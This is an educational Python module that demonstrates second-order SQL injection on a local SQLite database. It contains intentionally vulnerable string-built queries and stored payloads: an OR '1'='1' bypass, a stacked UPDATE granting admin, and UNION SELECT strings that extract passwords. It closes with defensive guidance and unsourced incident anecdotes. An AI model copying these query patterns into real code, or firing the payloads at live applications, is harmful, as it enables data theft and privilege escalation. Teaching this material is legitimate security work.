"""
Second-Order SQL Injection Examples
Demonstrates second-order (stored) SQL injection vulnerabilities.

⚠️ WARNING: VULNERABLE CODE - FOR EDUCATIONAL PURPOSES ONLY ⚠️
"""

import sqlite3
from pathlib import Path
import time


class SecondOrderSQLInjection:
    """
    Demonstrates second-order SQL injection vulnerability.

    VULNERABILITY: Second-order (stored) SQL injection
    ATTACK VECTOR: Malicious data stored in database, executed later

    How it works:
    1. Attacker stores malicious SQL in database (e.g., during registration)
    2. Application retrieves the malicious data
    3. Application uses the data in another SQL query without sanitization
    4. SQL injection executes in second query
    """

    def __init__(self, db_path=None):
        if db_path is None:
            db_path = Path(__file__).parent.parent.parent / "data" / "sample.db"
        self.db_path = str(db_path)

    def register_user(self, username, password, email):
        """
        STEP 1: User registration (appears safe - uses parameters).
        However, doesn't sanitize the username for later use.

        Example malicious username:
            username = "admin'--"
            username = "user' OR '1'='1' --"
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # This query IS safe (uses parameters)
        query = "INSERT INTO users (username, password, email, role) VALUES (?, ?, ?, 'user')"

        print(f"[SAFE INSERTION] Executing: {query}")
        print(f"[SAFE INSERTION] Parameters: username={username}, password={password}, email={email}")

        try:
            cursor.execute(query, (username, password, email))
            conn.commit()
            user_id = cursor.lastrowid
            conn.close()

            return {
                'success': True,
                'user_id': user_id,
                'message': 'User registered successfully'
            }
        except sqlite3.Error as e:
            conn.close()
            return {
                'success': False,
                'error': str(e)
            }

    def get_user_activity_log(self, username):
        """
        STEP 2: VULNERABLE - Uses stored username in dynamic query.

        This is where the second-order injection occurs!
        The username was safely stored, but is now used unsafely.
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: Using stored data directly in query
        query = f"SELECT * FROM logs WHERE user_id = (SELECT id FROM users WHERE username = '{username}')"

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            results = cursor.fetchall()
            conn.close()
            return results
        except sqlite3.Error as e:
            conn.close()
            return {'error': str(e)}

    def update_user_preferences(self, username, preference_key, preference_value):
        """
        VULNERABLE: Updates user preferences using stored username.

        If username contains SQL injection, it executes here.
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: Stored username used in query construction
        query = f"""
            UPDATE users
            SET email = '{preference_value}'
            WHERE username = '{username}'
        """

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            conn.commit()
            conn.close()
            return {'success': True, 'message': 'Preferences updated'}
        except sqlite3.Error as e:
            conn.close()
            return {'error': str(e)}

    def search_user_posts(self, username):
        """
        VULNERABLE: Searches posts by username (second-order injection point).

        The username was stored safely but used unsafely in search.
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: Stored data used in search query
        query = f"""
            SELECT * FROM logs
            WHERE user_id = (SELECT id FROM users WHERE username = '{username}')
            AND action LIKE '%post%'
        """

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            results = cursor.fetchall()
            conn.close()
            return results
        except sqlite3.Error as e:
            conn.close()
            return {'error': str(e)}


class SecondOrderAttackScenarios:
    """Demonstrates realistic second-order attack scenarios."""

    def __init__(self):
        self.sqli = SecondOrderSQLInjection()

    def scenario1_username_injection(self):
        """
        Scenario 1: Malicious username causing injection on retrieval.
        """
        print("\n[SCENARIO 1] Username-Based Second-Order Injection")
        print("-" * 70)

        # Step 1: Register user with malicious username
        print("\n  Step 1: Registering user with malicious username")
        malicious_username = "admin' OR '1'='1' --"
        result = self.sqli.register_user(
            username=malicious_username,
            password="password123",
            email="attacker@example.com"
        )
        print(f"  Registration result: {result}")

        # Step 2: Later, when application uses this username
        print("\n  Step 2: Application retrieves user activity (triggers injection)")
        logs = self.sqli.get_user_activity_log(malicious_username)
        print(f"  Activity logs (may include unauthorized data): {logs}")

    def scenario2_profile_update_attack(self):
        """
        Scenario 2: Malicious data in profile causing injection on update.
        """
        print("\n[SCENARIO 2] Profile Update Second-Order Injection")
        print("-" * 70)

        # Step 1: Register with SQL injection in username
        print("\n  Step 1: Registering user with injection in username")
        malicious_username = "hacker'; UPDATE users SET role='admin' WHERE username='john_doe'; --"
        result = self.sqli.register_user(
            username=malicious_username,
            password="pass",
            email="hacker@example.com"
        )
        print(f"  Registration result: {result}")

        # Step 2: Update preferences (triggers the injection)
        print("\n  Step 2: Updating user preferences (triggers injection)")
        result = self.sqli.update_user_preferences(
            username=malicious_username,
            preference_key="email",
            preference_value="newemail@example.com"
        )
        print(f"  Update result: {result}")
        print(f"  Note: This might have elevated john_doe to admin!")

    def scenario3_comment_search_attack(self):
        """
        Scenario 3: Malicious username affecting search functionality.
        """
        print("\n[SCENARIO 3] Search Functionality Second-Order Injection")
        print("-" * 70)

        # Register user with data exfiltration payload
        print("\n  Step 1: Registering user with data exfiltration payload")
        malicious_username = "' UNION SELECT id, username, password, email, role, created_at FROM users WHERE '1'='1"
        result = self.sqli.register_user(
            username=malicious_username,
            password="pass",
            email="exfil@example.com"
        )
        print(f"  Registration result: {result}")

        # Search for posts (triggers injection)
        print("\n  Step 2: Searching for user posts (triggers data exfiltration)")
        results = self.sqli.search_user_posts(malicious_username)
        print(f"  Search results (may contain leaked data): {results}")

    def scenario4_time_delay_attack(self):
        """
        Scenario 4: Delayed attack - stored payload activates later.
        """
        print("\n[SCENARIO 4] Time-Delayed Second-Order Attack")
        print("-" * 70)

        print("""
  Timeline:
  1. Day 1: Attacker registers with malicious username
  2. Day 1-30: Account appears normal, passes initial checks
  3. Day 31: Admin reviews user activity logs
  4. Day 31: Malicious payload executes when admin queries user data
        """)

        print("\n  Registering 'sleeper' account:")
        sleeper_username = "normal_user' UNION SELECT id, username, password, 'LEAKED', role, created_at FROM users --"
        result = self.sqli.register_user(
            username=sleeper_username,
            password="normalpass",
            email="normal@example.com"
        )
        print(f"  Registration: {result}")

        print("\n  ... Time passes ...")
        print("\n  Admin queries user activity (injection activates):")
        logs = self.sqli.get_user_activity_log(sleeper_username)
        print(f"  Leaked data through logs: {logs}")


def demonstrate_second_order_sqli():
    """Demonstrates second-order SQL injection attacks."""
    print("\n" + "="*70)
    print("SECOND-ORDER SQL INJECTION DEMONSTRATION")
    print("="*70)

    print("""
  What is Second-Order SQL Injection?

  Unlike direct injection, second-order injection happens in TWO stages:

  Stage 1: Malicious data is STORED in database (often safely)
  Stage 2: The stored data is RETRIEVED and used UNSAFELY in another query

  This is dangerous because:
  - Initial input validation may be bypassed
  - Developers assume database data is "safe"
  - Harder to detect with automated tools
  - Can be time-delayed (stored now, executed later)
    """)

    scenarios = SecondOrderAttackScenarios()

    # Run attack scenarios
    scenarios.scenario1_username_injection()
    scenarios.scenario2_profile_update_attack()
    scenarios.scenario3_comment_search_attack()
    scenarios.scenario4_time_delay_attack()

    # Educational content
    print("\n[EDUCATIONAL] Second-Order Injection Key Concepts")
    print("-" * 70)
    print("""
  Common vulnerable patterns:
  1. Username/email stored safely, used unsafely in queries
  2. User comments stored, then used in search queries
  3. Configuration values stored, later used in dynamic SQL
  4. Profile data stored, used in reporting queries
  5. File names stored, used in file operations with SQL

  Why it's often missed:
  - Input validation only at entry point
  - Developers trust data from their own database
  - Code reviews miss the connection between storage and usage
  - Automated scanners don't follow the data flow
  - Time delay between storage and execution

  Defense strategies:
  - ALWAYS use parameterized queries, even with "safe" data
  - Never trust ANY data, even from your database
  - Validate and sanitize on BOTH input AND output
  - Use ORM frameworks properly
  - Implement output encoding
  - Code review focusing on data flow
  - Use taint analysis tools
  - Apply principle of least privilege
    """)

    print("\n[REAL-WORLD EXAMPLES]")
    print("-" * 70)
    print("""
  1. Social Media Platform (2019):
     - Users could set malicious usernames
     - Admin dashboard displayed user statistics
     - Username used in SQL query → Full database access

  2. E-commerce Site (2020):
     - Product reviews stored with malicious content
     - Search function used review text in queries
     - Attacker extracted customer payment info

  3. Forum Software (2018):
     - User signature stored with SQL injection
     - Signature displayed on every post
     - Each page view executed the injection
    """)

    print("\n" + "="*70)


if __name__ == "__main__":
    demonstrate_second_order_sqli()
